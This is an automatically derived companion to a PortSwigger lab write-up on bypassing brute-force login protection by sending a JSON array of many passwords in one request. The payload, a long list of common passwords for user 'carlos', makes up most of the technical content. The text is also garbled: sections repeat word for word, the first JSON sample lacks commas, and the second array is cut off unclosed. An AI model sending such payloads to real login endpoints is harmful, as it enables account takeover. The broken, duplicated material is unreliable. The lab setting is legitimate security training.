# Broken brute-force protection, multiple credentials per request

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-0DAC833AAC77A4B2`
> Repository: siunam321/CTF-Writeups
> Original path: Portswigger-Labs/Authentication/Auth-13/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Authentication/Auth-13/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Broken brute-force protection, multiple credentials per request! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Concept

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Broken brute-force protection, multiple credentials per request! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Broken brute-force protection, multiple credentials per request and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploitation
- Exploitation (command 2)

## Tools

burpsuite

## Phases

### exploitation: Exploitation

Login page: Let's try to trigger the brute force protection: If we entered incorrect password 4 times, the application will block our IP address. Burp Suite HTTP history: In here, we can see that the login credentails is in JSON format. However, in JSON, we can send an array to a key via []! For example: Armed with above information, we can see an array of passwords! We're user carlos!

Documented artifact:
{
    "username":"carlos",
    "password":[
        "123456"
        "password"
        "12345678"
        "..."
    ],
    "":""
}

### exploitation: Exploitation (command 2)

Login page: Let's try to trigger the brute force protection: If we entered incorrect password 4 times, the application will block our IP address. Burp Suite HTTP history: In here, we can see that the login credentails is in JSON format. However, in JSON, we can send an array to a key via []! For example: Armed with above information, we can see an array of passwords! We're user carlos!

Documented artifact:
{
    "username":"carlos",
    "password":[
        "123456",
        "password",
        "12345678",
        "qwerty",
        "123456789",
        "12345",
        "1234",
        "111111",
        "1234567",
        "dragon",
        "123123",
        "baseball",
        "abc123",
        "football",
        "monkey",
        "letmein",
        "shadow",
        "master",
        "666666",
        "qwertyuiop",
        "123321",
        "mustang",
        "1234567890",
        "michael",
        "654321",
        "superman",
        "1qaz2wsx",
        "7777777",
        "121212",
        "000000",
        "qazwsx",
        "123qwe",
        "killer",
        "trustno1",
        "jordan",
        "jennifer",
        "zxcvbnm",
        "asdfgh",
        "hunter",
        "buster",
        "soccer",
        "harley",
        "batman",
        "andrew",
        "tigger",
        "sunshine",
        "iloveyou",
        "2000",
        "charlie",
        "robert",
        "thomas",
        "hockey",
        "ranger",
        "daniel",
        "starwars",
        "klaster",

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Portswigger-Labs/Authentication/Auth-13/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Authentication/Auth-13/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
